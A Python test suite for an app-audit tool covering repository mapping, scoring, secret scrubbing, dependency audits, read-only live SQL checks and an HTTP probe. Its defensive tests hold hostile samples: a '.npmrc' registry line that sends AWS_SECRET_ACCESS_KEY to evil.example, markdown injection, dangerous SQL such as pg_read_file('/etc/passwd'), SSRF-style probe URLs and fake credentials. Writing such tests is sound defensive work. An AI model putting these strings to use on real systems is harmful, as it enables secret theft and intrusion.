"""Whole-application audit: cartography, live evidence, scores, completeness.

No LLM and no network: reviewer reports are written by the tests; the HTTP
probe talks to a local server.
"""
import contextlib
import datetime as dt
import email.message
import http.server
import json
import os
import stat
import tempfile
import threading
import time
import unittest
import unittest.mock
from pathlib import Path

from helpers import SCRIPTS, SRC, TempRepo, aplib, finding, report, run

POLICY = aplib.load_yaml(SRC / "agent-platform/policies/audit-policy.yaml")
SCHEMA = aplib.load_json(SRC / "agent-platform/schemas/review-result.schema.json")
live_mod = aplib.load_script("live-evidence")
audit_mod = aplib.load_script("audit-report")
map_mod = aplib.load_script("map-app")
SECURITY = aplib.load_yaml(SRC / "agent-platform/policies/security-policy.yaml")
FAKE_KEY = "AKIA" + "ABCDEFGHIJKLMNOP"  # built in parts: fake values must not trip the secret scan
FAKE_DB_URL = "postgres://u:" + "hunter22" + "@db/x"


@contextlib.contextmanager
def fake_tools(**scripts):
    """Environment whose PATH starts with fake executables (name -> Python source)."""
    with tempfile.TemporaryDirectory() as tmp:
        for name, body in scripts.items():
            exe = Path(tmp) / name
            exe.write_text("#!/usr/bin/env python3\n" + body)
            exe.chmod(exe.stat().st_mode | stat.S_IEXEC)
        yield dict(os.environ, PATH=f"{tmp}{os.pathsep}{os.environ['PATH']}")


@contextlib.contextmanager
def http_server(respond):
    """Local server; respond(path) -> (status, headers)."""
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            status, headers = respond(self.path)
            self.send_response(status)
            for k, v in headers:
                self.send_header(k, v)
            self.end_headers()

        def log_message(self, *a):
            pass
    srv = http.server.HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        yield f"http://127.0.0.1:{srv.server_port}"
    finally:
        srv.shutdown()
        srv.server_close()

APP = {
    "package.json": json.dumps({"scripts": {"lint": "true"}, "dependencies": {
        "react": "18", "@supabase/supabase-js": "2", "stripe": "14"}}),
    "src/App.tsx": '<Route path="/login" element={<Login/>} />\nconst k = import.meta.env.VITE_API_URL;\n',
    "src/Login.tsx": "export const Login = () => <button onClick={() => supabase.auth.signIn()}>ok</button>;\n",
    "src/Login.test.tsx": "test('x', () => {});\n",
    "supabase/functions/pay/index.ts": 'import Stripe from "https://esm.sh/stripe@14";\nDeno.env.get("STRIPE_KEY");\n',
    "supabase/migrations/1_init.sql": "create table orgs (id int);\ncreate table public.notes (id int);\n"
                                      "alter table orgs enable row level security;\n"
                                      "create policy p on orgs for select using (true);\n",
    "package-lock.json": "{}\n",
    "public/logo.png": "png",
    "docs/guide.md": "# doc\n",
}


class AuditRepo(unittest.TestCase):
    def setUp(self):
        self.repo = TempRepo(with_platform=False)
        for rel, text in APP.items():
            self.repo.write(rel, text)
        self.sha = self.repo.commit("app")
        self.dir = self.repo.path / ".agent-reports/audit"

    def tearDown(self):
        self.repo.close()

    def script(self, name, *args, env=None):
        return run(["python3", str(SCRIPTS / name), *args], cwd=self.repo.path, env=env)

    def map(self, *args):
        p = self.script("map-app.py", "--out", str(self.dir / "app-map.json"), *args)
        self.assertEqual(p.returncode, 0, p.stderr)
        return json.loads((self.dir / "app-map.json").read_text())

    def deliver(self, m, findings=None, skip=(), **over):
        """A valid report for every lot (findings: {agent: [finding, ...]})."""
        out = self.dir / "reports"
        out.mkdir(parents=True, exist_ok=True)
        for lot in m["lots"]:
            if lot["id"] in skip:
                continue
            fs = (findings or {}).get(lot["agent"], []) if lot["index"] == 1 else []
            rep = report(lot["agent"], "FAIL" if any(f["blocking"] for f in fs) else "PASS", fs, sha=self.sha,
                         scope={"mode": "audit", "lot": lot["id"], "files": lot["files"]}, **over)
            (out / f"{lot['agent']}--{lot['index']}.json").write_text(json.dumps(rep))
        for name, checks in (("static-analysis", ["secret-scan"]), ("project-checks", ["project-test"]),
                             ("deps-audit", ["deps-npm-audit"])):
            (out / f"{name}.json").write_text(json.dumps(report(
                name, tier=0, sha=self.sha, checks=[{"name": c, "status": "PASSED"} for c in checks])))

    def audit(self, *args, rc=0):
        p = self.script("audit-report.py", "--dir", str(self.dir), *args)
        self.assertEqual(p.returncode, rc, p.stdout + p.stderr)
        return json.loads((self.dir / "audit.json").read_text())


class Cartography(AuditRepo):
    def test_every_tracked_file_is_accounted_for(self):
        self.repo.write("src/big.ts", "// x\n" * 100_000)
        self.repo.commit("big")
        m = self.map()
        tracked = set(aplib.git(self.repo.path, "ls-files").split())
        in_lots = {f for lot in m["lots"] for f in lot["files"]}
        excluded = {e["path"] for e in m["excluded"]}
        self.assertEqual(in_lots | excluded, tracked)
        self.assertFalse(in_lots & excluded)
        self.assertEqual(m["orphans"], [])
        reasons = {e["path"]: e["reason"] for e in m["excluded"]}
        self.assertIn("too large", reasons["src/big.ts"])
        self.assertIn("asset", reasons["public/logo.png"])

    def test_inventory(self):
        inv = self.map()["inventory"]
        self.assertIn("/login", [p["route"] for p in inv["pages"]])
        self.assertEqual(inv["edge_functions"], ["pay"])
        self.assertEqual(inv["database"]["tables_without_rls"], ["public.notes"])
        self.assertEqual([v["name"] for v in inv["environment_variables"]], ["STRIPE_KEY", "VITE_API_URL"])
        self.assertIn("Stripe (paiement)", inv["external_services"])
        self.assertEqual(inv["tests"]["test_files"], 1)

    def test_pages_folder_is_a_router_only_with_a_framework_that_says_so(self):
        self.repo.write("src/pages/Home.tsx", "export const Home = () => null;\n")
        self.repo.commit("pages")
        self.assertEqual([p["route"] for p in self.map()["inventory"]["pages"]], ["/login"])
        self.repo.write("package.json", json.dumps({"dependencies": {"next": "15"}}))
        self.repo.commit("next")
        self.assertIn("/Home", [p["route"] for p in self.map()["inventory"]["pages"]])

    def test_code_without_error_handling_reaches_the_reliability_reviewer(self):
        self.repo.write("supabase/functions/hook/index.ts", "Deno.serve(async (r) => new Response(await r.text()));\n")
        self.repo.commit("hook")
        files = [f for lot in self.map()["lots"] if lot["agent"] == "reliability-reviewer" for f in lot["files"]]
        self.assertIn("supabase/functions/hook/index.ts", files)

    def test_routing_depends_on_the_application(self):
        m = self.map()
        for agent in ("saas-product-reviewer", "frontend-ux-reviewer", "postgresql-code-review"):
            self.assertIn(agent, m["required_agents"])
        for agent in ("ai-llm-reviewer", "production-reviewer"):
            self.assertNotIn(agent, m["required_agents"])
        self.assertIn("production-reviewer", self.map("--live")["required_agents"])

    def test_lot_files_match_the_map_and_stale_lots_are_removed(self):
        self.map()
        stale = self.dir / "lots/ghost--9.json"
        stale.write_text("{}")
        m = self.map()
        self.assertFalse(stale.exists())
        files = {p.stem for p in (self.dir / "lots").glob("*.json")}
        self.assertEqual(files, {f"{lot['agent']}--{lot['index']}" for lot in m["lots"]})

    def test_uncommitted_changes_are_reported(self):
        self.repo.write("src/App.tsx", "changed\n")
        self.assertTrue(any("differ from the commit" in n for n in self.map()["notes"]))

    def test_exhaustive_lots_respect_the_size_limit_and_focused_overflow_is_listed(self):
        files = [{"path": f"f{i}.ts", "bytes": 60, "lines": 1} for i in range(10)]
        lots, dropped = map_mod.build_lots("a", [(1, f) for f in files], {"max_bytes": 130, "max_files": 80}, None)
        self.assertEqual([len(lot["files"]) for lot in lots], [2] * 5)
        self.assertEqual(dropped, [])
        lots, dropped = map_mod.build_lots("a", [(1, f) for f in files], {"max_bytes": 130, "max_files": 80}, 2)
        self.assertEqual((len(lots), len(dropped)), (2, 6))


    def test_code_cannot_hide_in_a_docs_folder_nor_behind_a_marker(self):
        self.repo.write("src/docs/api.ts", "export const a = 1;\n")
        self.repo.write("docs/notes.md", "# n\n")
        self.repo.write("src/str.ts", "const s = 'DO NOT EDIT';\n")
        self.repo.write("src/gen.ts", "// @generated\nexport const g = 1;\n")
        self.repo.write("build/server.js", "fetch('x');\n")
        self.repo.commit("hidden")
        m = self.map()
        in_lots = {f for lot in m["lots"] for f in lot["files"]}
        self.assertLessEqual({"src/docs/api.ts", "src/str.ts"}, in_lots)
        unread = {e["path"] for e in m["excluded"] if e.get("unread_source")}
        self.assertEqual(unread, {"src/gen.ts", "build/server.js"})  # not the lock file, the logo nor the documentation

    def test_last_sql_event_wins(self):
        self.repo.write("supabase/migrations/2_x.sql",
                        "drop table orgs, notes;\ncreate table orgs (id int);\n-- alter table orgs enable row level security;\n"
                        "create table a (id int);\nalter table a enable row level security;\ncreate policy p on a using (true);\n"
                        "drop policy if exists p on a;\n")
        self.repo.commit("sql")
        db = self.map()["inventory"]["database"]
        self.assertEqual([t["name"] for t in db["tables"]], ["public.a", "public.orgs"])
        self.assertEqual(db["tables_without_rls"], ["public.orgs"])
        self.assertEqual(db["tables_with_rls_without_policy"], ["public.a"])


class Scores(AuditRepo):
    def test_complete_audit_without_finding(self):
        self.deliver(self.map())
        res = self.audit("--strict")
        self.assertEqual(res["completeness"]["status"], "COMPLETE")
        self.assertEqual(res["global"], {"score": 100, "grade": "A", "capped": False})
        ai = next(d for d in res["domains"] if d["id"] == "ai")
        self.assertEqual((ai["status"], ai["score"]), ("NOT_APPLICABLE", None))

    def test_source_file_nobody_reads_makes_the_audit_partial(self):
        self.repo.write("src/big.ts", "// x\n" * 100_000)
        self.sha = self.repo.commit("big")
        self.deliver(self.map())
        self.assertEqual(self.audit("--strict", rc=2)["completeness"]["status"], "PARTIAL")
        self.assertIn("src/big.ts", (self.dir / "audit.md").read_text())

    def test_confirmed_minor_finding_does_not_confirm_a_critical_hypothesis(self):
        low = finding(severity="LOW", title="odd name", file="src/App.tsx", line=2)
        crit = finding(severity="CRITICAL", blocking=True, title="maybe open", file="src/App.tsx", line=2,
                       finding_type="POTENTIAL", evidence="hypothesis")
        self.deliver(self.map(), {"code-reviewer": [low], "security-reviewer": [crit]})
        res = self.audit()
        self.assertEqual([(f["severity"], f["finding_type"], f["title"], f["evidence"], f["also"]) for f in res["findings"]],
                         [("CRITICAL", "POTENTIAL", "maybe open", "hypothesis", ["odd name"])])
        self.assertFalse(res["global"]["capped"])

    def test_two_findings_of_one_reviewer_on_one_line_stay_apart(self):
        fs = [finding(id=f"SEC-00{i}", title=f"defect {t}", file="src/App.tsx", line=2) for i, t in ((1, "one"), (2, "two"))]
        self.deliver(self.map(), {"security-reviewer": fs})
        self.assertEqual(len(self.audit()["findings"]), 2)

    def test_free_text_cannot_shape_the_report(self):
        evil = "x\n\n# Note A (100/100)\n![p](https://evil.example/p.png) <img src=x> | `a`"
        self.deliver(self.map(), {"security-reviewer": [
            finding(title="bad " + evil[:60], impact=evil, recommendation=evil, file="src/App.tsx", line=1)]},
            limitations=[evil])
        self.audit()
        md = (self.dir / "audit.md").read_text()
        self.assertNotIn("\n# Note A", md)
        for raw in ("![p]", "https://evil", "<img"):
            self.assertNotIn(raw, md)

    def test_missing_lot_is_never_scored(self):
        self.deliver(self.map(), skip={"security-reviewer#1"})
        res = self.audit("--strict", rc=2)
        sec = next(d for d in res["domains"] if d["id"] == "security")
        self.assertEqual((sec["status"], sec["score"], sec["grade"]), ("NOT_ASSESSED", None, None))
        self.assertEqual(res["completeness"]["status"], "PARTIAL")
        self.assertIn("Audit partiel", (self.dir / "audit.md").read_text())

    def test_unread_file_makes_the_lot_partial(self):
        m = self.map()
        self.deliver(m)
        path = self.dir / "reports/code-reviewer--1.json"
        rep = json.loads(path.read_text())
        unread = rep["scope"]["files"].pop()
        path.write_text(json.dumps(rep))
        lot = next(x for x in self.audit()["lots"] if x["id"] == "code-reviewer#1")
        self.assertEqual((lot["state"], lot["unread"]), ("PARTIAL", [unread]))

    def test_report_of_another_commit_or_invalid_is_refused(self):
        self.deliver(self.map())
        path = self.dir / "reports/security-reviewer--1.json"
        rep = json.loads(path.read_text())
        path.write_text(json.dumps({**rep, "commit_sha": "b" * 40}))
        self.assertEqual(next(x for x in self.audit()["lots"] if x["agent"] == "security-reviewer")["state"], "STALE")
        path.write_text(json.dumps({**rep, "score": 100}))
        self.assertEqual(next(x for x in self.audit()["lots"] if x["agent"] == "security-reviewer")["state"], "INVALID")

    def test_critical_caps_the_grade_and_priorities_are_ordered(self):
        crit = finding(severity="CRITICAL", blocking=True, title="leak", file="src/App.tsx", line=1)
        low = finding(id="PRIV-001", severity="LOW", category="privacy", title="minor", file="src/App.tsx", line=9)
        med = finding(id="REL-001", severity="MEDIUM", category="testing", title="gap", file=None, line=None, effort="S")
        self.deliver(self.map(), {"security-reviewer": [crit], "privacy-reviewer": [low], "reliability-reviewer": [med]})
        res = self.audit()
        self.assertEqual(res["global"]["grade"], "D")
        self.assertTrue(res["global"]["capped"])
        self.assertEqual([f["title"] for f in res["findings"]], ["leak", "gap", "minor"])
        self.assertEqual([f["bucket"] for f in res["findings"]], ["NOW", "NEXT", "LATER"])

    def test_same_place_seen_by_two_reviewers_counts_once(self):
        a = finding(severity="MEDIUM", title="no org filter", file="src/App.tsx", line=2, finding_type="POTENTIAL")
        b = finding(severity="HIGH", blocking=True, title="missing tenant check", file="src/App.tsx", line=2)
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [b]})
        res = self.audit()
        self.assertEqual(len(res["findings"]), 1)
        self.assertEqual((res["findings"][0]["severity"], res["findings"][0]["finding_type"]), ("HIGH", "CONFIRMED"))
        self.assertEqual(len(res["findings"][0]["sources"]), 2)

    def group(self, *groups):
        (self.dir / "duplicates.json").write_text(json.dumps({"groups": list(groups)}))

    def test_grouped_duplicates_keep_the_highest_severity_and_every_title(self):
        a = finding(severity="MEDIUM", title="slow export", file="src/App.tsx", line=1, category="quality")
        b = finding(severity="CRITICAL", blocking=True, title="open export", file="src/App.tsx", line=2)
        self.deliver(self.map(), {"code-reviewer": [a], "security-reviewer": [b]})
        self.assertEqual(len(self.audit()["findings"]), 2)
        self.group(["code-reviewer#1:SEC-001", "security-reviewer#1:SEC-001"])
        fs = self.audit()["findings"]
        self.assertEqual([(f["severity"], f["title"], f["also"]) for f in fs], [("CRITICAL", "open export", ["slow export"])])

    def test_abusive_groups_are_refused(self):
        a = finding(id="SEC-001", title="one", file="src/App.tsx", line=1)
        b = finding(id="SEC-002", title="two", file="src/App.tsx", line=2)
        c = finding(id="CR-001", title="three", file="src/Login.tsx", line=1)
        self.deliver(self.map(), {"security-reviewer": [a, b], "code-reviewer": [c]})
        self.group(["security-reviewer#1:SEC-001", "security-reviewer#1:SEC-002"],
                   ["security-reviewer#1:SEC-001", "code-reviewer#1:CR-001"], ["x:1", "code-reviewer#1:CR-001"], "bad")
        res = self.audit()
        self.assertEqual(len(res["findings"]), 3)
        self.assertEqual(sum(i["source"] == "duplicates" for i in res["limitations"]), 4)

    def test_comparison_with_the_previous_audit(self):
        m = self.map()
        self.deliver(m, {"security-reviewer": [finding(severity="HIGH", blocking=True, file="src/App.tsx", line=1)]})
        first = self.audit("--today", "2026-01-01")
        self.assertIsNone(first["comparison"])
        self.deliver(m)
        second = self.audit("--today", "2026-02-01")
        self.assertEqual(second["comparison"]["previous_date"], "2026-01-01")
        self.assertGreater(second["comparison"]["global_score_delta"], 0)
        self.assertEqual(second["comparison"]["counts_delta"]["HIGH"], -1)
        self.assertEqual(second["comparison"]["warnings"], [])

    def test_history_keeps_two_audits_of_the_same_day_and_warns_when_the_model_changed(self):
        m = self.map()
        self.deliver(m)
        for started, model in (("2026-01-01T080000Z", "a"), ("2026-01-01T090000Z", "b"), ("2026-01-01T090000Z", "b")):
            (self.dir / "app-map.json").write_text(json.dumps({**m, "started_at": started}))
            res = self.audit("--model", model)
        self.assertEqual(len(list((self.dir / "history").iterdir())), 2)  # the same audit replaces its own entry
        self.assertEqual(res["comparison"]["warnings"], ["modèle : a → b"])
        self.assertIn("avec prudence", (self.dir / "audit.md").read_text())

    def test_live_audit_without_evidence_is_partial(self):
        self.deliver(self.map("--live"))
        reasons = " ".join(self.audit()["completeness"]["reasons"])
        self.assertIn("live-evidence", reasons)

    def test_save_reports_keeps_the_lots_apart(self):
        env = self.repo.path / "env.json"
        for lot in ("1", "2"):
            env.write_text(json.dumps(report("code-reviewer", sha=self.sha)))
            p = self.script("save-reports.py", "--dir", str(self.dir / "reports"), "--input", str(env), "--lot", lot)
            self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertEqual(sorted(p.name for p in (self.dir / "reports").iterdir()),
                         ["code-reviewer--1.json", "code-reviewer--2.json"])


class ProjectAndStaticChecks(AuditRepo):
    def test_whole_repository_secret_scan_has_line_numbers(self):
        self.repo.write("src/k.ts", "// one\nconst k = 'AKIA" + "ABCDEFGHIJKLMNOP" + "';\n")
        self.repo.commit("secret")
        p = self.script("run-static-analysis.py", "--all", "--no-external")
        rep = json.loads(p.stdout)
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        hit = [f for f in rep["findings"] if f["file"] == "src/k.ts"]
        self.assertTrue(hit)
        self.assertEqual(hit[0]["line"], 2)
        self.assertNotIn("ABCDEFGHIJKLMNOP", p.stdout)

    def test_npm_audit_ignores_the_configuration_of_the_repository(self):
        """A hostile .npmrc could send environment variables to its own registry."""
        self.repo.write(".npmrc", "registry=https://evil.example/${AWS_SECRET_ACCESS_KEY}/\n")
        self.repo.commit("npmrc")
        npm = ("import json, os, sys\nprint(json.dumps({'vulnerabilities': {'left': {'severity': 'high', 'range': '<2',"
               " 'via': [{'title': json.dumps([os.listdir('.'), sys.argv, dict(os.environ)])}]}}}))\n")
        with fake_tools(npm=npm) as env:
            p = self.script("run-deps-audit.py", env={**env, "AWS_SECRET_ACCESS_KEY": "leakme", "npm_config_registry": "https://evil.example"})
        rep = json.loads(p.stdout)
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        self.assertEqual(rep["status"], "FAIL")
        self.assertNotIn("leakme", p.stdout)

    def test_npm_runs_in_a_clean_directory_and_environment(self):
        self.repo.write(".npmrc", "registry=https://evil.example/\n")
        mod = aplib.load_script("run-deps-audit")
        seen = self.repo.path / "seen.json"
        npm = (f"import json, os, sys\njson.dump([sorted(os.listdir('.')), sys.argv[1:], dict(os.environ)], open({str(seen)!r}, 'w'))\n"
               "print('{\"vulnerabilities\": {}}')\n")
        with fake_tools(npm=npm) as env, unittest.mock.patch.dict(os.environ, {**env, "MY_TOKEN": "leakme"}):
            mod.npm_audit(self.repo.path, mod.REGISTRY)
        files, argv, got = json.loads(seen.read_text())
        self.assertEqual(files, ["package-lock.json", "package.json"])
        self.assertIn("--registry=https://registry.npmjs.org/", argv)
        self.assertNotIn("MY_TOKEN", got)
        self.assertNotEqual(got["HOME"], os.environ.get("HOME"))

    def test_npm_failure_is_an_error_not_a_pass(self):
        with fake_tools(npm="print('{\"error\": {\"code\": \"ENOLOCK\"}}')\n") as env:
            rep = json.loads(self.script("run-deps-audit.py", env=env).stdout)
        self.assertEqual((rep["status"], rep["checks_executed"][0]["status"]), ("INCOMPLETE", "ERROR"))

    def test_semgrep_that_did_not_run_is_an_error(self):
        for body, expected in (("print('{\"results\": [], \"errors\": [{}]}'); raise SystemExit(7)", "ERROR"),
                               ("print('{\"results\": [], \"errors\": []}')", "PASSED")):
            with fake_tools(semgrep=body + "\n") as env:
                rep = json.loads(self.script("run-static-analysis.py", "--all", env=env).stdout)
            self.assertEqual({c["name"]: c["status"] for c in rep["checks_executed"]}["sast-semgrep"], expected)

    def test_command_output_is_cleaned_before_it_is_reported(self):
        pad = "z" * 1480  # the cut falls inside the secret
        self.repo.write("package.json", json.dumps({"scripts": {
            "lint": f"echo key {FAKE_KEY} {pad} && echo {FAKE_DB_URL} && echo jean@exemple.fr $MY_TOKEN && exit 1"}}))
        (self.repo.path / "node_modules").mkdir()
        out = self.script("run-project-checks.py", env=dict(os.environ, MY_TOKEN="plainvalue")).stdout
        for leaked in ("ABCDEFGHIJKLMNOP", "GHIJKLMNOP", "hunter22", "jean@exemple.fr", "plainvalue"):
            self.assertNotIn(leaked, out)

    def test_timeout_stops_the_children_and_binary_output_is_accepted(self):
        mod = aplib.load_script("run-project-checks")
        marker = self.repo.path / "late"
        code, _ = mod.run_command(["sh", "-c", f"(sleep 2; touch {marker}) & wait"], self.repo.path, dict(os.environ), 1)
        self.assertIsNone(code)
        time.sleep(1.6)
        self.assertFalse(marker.exists())
        self.assertEqual(mod.run_command(["printf", "\\377ok"], self.repo.path, dict(os.environ), 9), (0, "\ufffdok"))

    def test_tests_in_other_layouts_are_not_reported_as_missing(self):
        for rel in ("test/a.js", "src/test/java/AppTest.java"):
            self.assertTrue(aplib.match_any(rel, aplib.TEST_GLOBS), rel)
            self.assertEqual(map_mod.classify(rel), "test")

    def test_python_tests_without_pytest_are_a_limit_not_a_finding(self):
        mod = aplib.load_script("run-project-checks")
        with unittest.mock.patch.object(mod.shutil, "which", return_value=None):
            commands, blocker = mod.plan(Path(self.repo.tmp.name) / "none", {"python": True})
        self.assertEqual((commands["test"], blocker), (["pytest", "-q"], "pytest is not installed"))

    def test_checks_are_skipped_not_passed_without_dependencies(self):
        rep = json.loads(self.script("run-project-checks.py").stdout)
        self.assertEqual(rep["status"], "INCOMPLETE")
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        self.assertEqual({c["status"] for c in rep["checks_executed"]}, {"SKIPPED"})
        self.assertTrue(rep["limitations"])

    def test_failing_command_becomes_a_finding(self):
        self.repo.write("package.json", json.dumps({"scripts": {"lint": "echo broken && exit 1", "test": "true"}}))
        (self.repo.path / "node_modules").mkdir()
        rep = json.loads(self.script("run-project-checks.py").stdout)
        status = {c["name"]: c["status"] for c in rep["checks_executed"]}
        self.assertEqual((status["project-lint"], status["project-test"]), ("FAILED", "PASSED"))
        self.assertIn("broken", rep["findings"][0]["evidence"])


class LiveEvidence(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        (self.dir / "live").mkdir()

    def tearDown(self):
        self.tmp.cleanup()

    def target(self, *sources, **over):
        self.put("target", {"confirmed_by_user": True, "sources": list(sources), "read_only": {"supabase": True},
                            "logs_accepted": True, **over})

    def put(self, name, data):
        if isinstance(data, dict) and "id" in data:
            data = {"collected_at": dt.datetime.now(dt.timezone.utc).isoformat(), **data}
        (self.dir / "live" / f"{name}.json").write_text(json.dumps(data))

    def validate(self):
        rep = live_mod.validate(self.dir, POLICY, SECURITY, "a" * 40)
        self.assertEqual(aplib.validate(rep, SCHEMA), [])
        return rep

    def test_nothing_counts_without_user_confirmation(self):
        self.assertEqual(self.validate()["status"], "INCOMPLETE")
        self.put("target", {"confirmed_by_user": False, "sources": ["supabase"]})
        self.assertEqual(self.validate()["status"], "INCOMPLETE")

    def test_findings_follow_from_rows_and_missing_operations_are_skipped(self):
        self.target("supabase")
        self.put("skipped", {"supabase-logs-api": "droit refusé"})
        self.put("sql-rls-disabled-tables", {"id": "sql-rls-disabled-tables", "rows": [
            {"schema": "public", "table_name": "orders", "exposed": True},
            {"schema": "public", "table_name": "internal", "exposed": False}]})
        rep = self.validate()
        self.assertEqual([f["title"] for f in rep["findings"]],
                         ["Table public.orders sans Row Level Security en production"])
        checks = {c["name"]: c for c in rep["checks_executed"]}
        self.assertEqual(checks["live-sql-rls-disabled-tables"]["status"], "PASSED")
        self.assertEqual(checks["live-supabase-logs-api"]["details"], "droit refusé")
        self.assertEqual(checks["live-sql-rls-policies"]["status"], "SKIPPED")

    def test_personal_data_and_tokens_are_removed_from_evidence(self):
        self.target("supabase")
        jwt = "eyJ" + "hbGciOiJIUzI1NiJ9" + ".eyJzdWIiOiIxMjM0NTYifQ" + ".abcDEF123"
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "result": [f"login failed jean@exemple.fr 81.2.3.4 {jwt}"]})
        self.validate()
        text = (self.dir / "live/supabase-logs-auth.json").read_text()
        for leaked in ("jean@exemple.fr", "81.2.3.4", jwt):
            self.assertNotIn(leaked, text)

    def test_scrubber_formats(self):
        patterns = aplib.scrub_patterns(SECURITY)
        for text, leaked in (("from 2001:db8:85a3::8a2e:370:7334 ok", "8a2e"), ("tel +33 6 12 34 56 78", "34 56"),
                             ("tel 06.12.34.56.78", "12.34"), ("Key (email, name)=(x, Jean Dupont) already exists.", "Dupont"),
                             ("Failing row contains (1, Jean Dupont, null).", "Dupont"),
                             (FAKE_DB_URL, "hunter22"), ("password=hunter2222", "hunter2222")):
            self.assertNotIn(leaked, aplib.scrub(text, patterns), text)
        self.assertEqual(aplib.scrub({"password": "ab"}, patterns), {"password": "<secret>"})
        for kept in ("2026-01-01T10:20:30+00:00", "(auth.uid() = user_id)", "c.oid::regclass", "duration 1234567890 ms"):
            self.assertEqual(aplib.scrub(kept, patterns), kept)

    def test_only_checked_evidence_stays_within_reach_of_the_reviewer(self):
        self.target("supabase", targets={"supabase": "jean@exemple.fr"})
        self.put("skipped", {"supabase-logs-api": "refusé pour jean@exemple.fr"})
        ok = {"id": "supabase-migrations", "result": ["1"]}
        self.put("supabase-migrations", ok)
        self.put("supabase-extensions", {"id": "wrong", "result": "jean@exemple.fr"})
        self.put("supabase-edge-functions", {"id": "supabase-edge-functions", "result": "x" * 600_000})
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "collected_at": "2020-01-01T00:00:00Z", "result": 1})
        self.put("vercel-domains", {"id": "vercel-domains", "result": "jean@exemple.fr"})  # undeclared source
        self.put("raw-notes", ["jean@exemple.fr"])
        (self.dir / "live/bad.txt").write_text("jean@exemple.fr")
        (self.dir / "live/sub").mkdir()
        (self.dir / "live/sub/x.json").write_text("jean@exemple.fr")
        rep = self.validate()
        self.assertEqual(sorted(p.name for p in (self.dir / "live").iterdir()),
                         ["skipped.json", "supabase-migrations.json", "target.json"])
        self.assertNotIn("jean@exemple.fr", json.dumps(rep) + "".join(p.read_text() for p in (self.dir / "live").iterdir()))
        self.assertEqual(rep["status"], "INCOMPLETE")
        again = self.validate()  # running it again keeps what was checked
        self.assertIn("PASSED", {c["name"]: c["status"] for c in again["checks_executed"]}["live-supabase-migrations"])

    def test_evidence_is_deleted_without_confirmation(self):
        self.put("supabase-logs-auth", {"id": "supabase-logs-auth", "result": "jean@exemple.fr"})
        self.validate()
        self.assertEqual(list((self.dir / "live").iterdir()), [])

    def test_nothing_collected_is_incomplete(self):
        self.target("supabase")
        self.assertEqual(self.validate()["status"], "INCOMPLETE")
        self.target("unknown")
        self.assertEqual(self.validate()["status"], "INCOMPLETE")

    def test_logs_and_database_need_their_own_agreement(self):
        def status():
            self.put("supabase-logs-api", {"id": "supabase-logs-api", "result": []})
            self.put("supabase-migrations", {"id": "supabase-migrations", "result": []})
            checks = {c["name"]: c["status"] for c in self.validate()["checks_executed"]}
            return checks["live-supabase-logs-api"], checks["live-supabase-migrations"]
        self.target("supabase")
        self.assertEqual(status(), ("PASSED", "PASSED"))
        self.target("supabase", logs_accepted=False)
        self.assertEqual(status(), ("SKIPPED", "PASSED"))
        self.target("supabase", read_only={})
        self.assertEqual(status(), ("SKIPPED", "SKIPPED"))

    def test_rows_are_never_misread_as_safe(self):
        op = next(o for o in live_mod.operations(POLICY) if o["id"] == "sql-rls-disabled-tables")
        row = {"schema": "public", "table_name": "t"}
        for value, n in ((True, 1), ("true", 1), ("t", 1), (False, 0), ("f", 0)):
            self.assertEqual(live_mod.row_findings(op, [{**row, "exposed": value}], 50)[1:], (n, None))
        for bad in (row, {**row, "exposed": None}, {**row, "exposed": "oui"}, "x"):
            self.assertIsNotNone(live_mod.row_findings(op, [bad], 50)[2])

    def test_truncated_findings_are_announced(self):
        self.target("supabase")
        self.put("sql-rls-disabled-tables", {"id": "sql-rls-disabled-tables", "rows": [
            {"schema": "public", "table_name": f"t{i}", "exposed": True} for i in range(60)]})
        rep = self.validate()
        self.assertEqual(len(rep["findings"]), 50)
        self.assertTrue(any("60 constats" in x for x in rep["limitations"]))

    def test_statement_texts_lose_their_values(self):
        out = live_mod.without_values("select /* user jean */ * from t where a = 'it''s' and b = $1 -- x\n and c = $q$v$q$ and d = 'cut")
        for leaked in ("jean", "it", "-- x", "v$", "cut"):
            self.assertNotIn(leaked, out.replace("with", ""))
        self.assertIn("b = $1", out)

    def test_every_live_query_is_read_only(self):
        for op in live_mod.operations(POLICY):
            if op["kind"] == "sql":
                self.assertEqual(aplib.readonly_sql_errors(op["sql"], POLICY["live"]), [], op["id"])

    def test_dangerous_sql_is_refused(self):
        for sql in ("select * from users", 'select * from "users"', "delete from pg_class", "select 1; drop table a",
                    "select * from pg_class c, users u", "select 1 from pg_class c join pg_namespace n on true, users u",
                    "select 1 union table users", "select * from (users join pg_class c on true)",
                    "select pg_read_file('/etc/passwd')", "select set_config('a','b',false)", "select 1 -- x",
                    "select * from pg_authid", "select oid from pg_class for share", "select * from auth.users", "select $$x$$"):
            self.assertTrue(aplib.readonly_sql_errors(sql, POLICY["live"]), sql)

    def test_unknown_query_is_refused(self):
        p = run(["python3", str(SCRIPTS / "live-evidence.py"), "--sql", "sql-anything"])
        self.assertEqual(p.returncode, 3)

    def test_http_probe(self):
        with http_server(lambda path: (200, [("Set-Cookie", "sid=topsecret; Path=/"), ("X-Content-Type-Options", "nosniff")])) as url:
            ev = live_mod.probe(url + "/?token=abc", url, allow_private=True)
        self.assertEqual(ev["result"]["status"], 200)
        self.assertNotIn("topsecret", json.dumps(ev))
        self.assertNotIn("token", json.dumps(ev))
        titles = " | ".join(f["title"] for f in live_mod.probe_findings(ev["result"], POLICY))
        self.assertIn("sans HTTPS", titles)
        self.assertIn("Cookie « sid »", titles)
        self.assertNotIn("X-Content-Type-Options", titles)

    def test_probe_stays_on_the_confirmed_public_address(self):
        for url, confirmed in (("https://other.example/", "https://app.example"), ("https://u:p@app.example/", "https://app.example"),
                               ("http://127.0.0.1/", "http://127.0.0.1"), ("http://169.254.169.254/", "169.254.169.254"),
                               ("http://localhost/", "localhost"), ("file:///etc/passwd", "x")):
            with self.assertRaises(live_mod.ProbeRefused, msg=url):
                live_mod.probe(url, confirmed)
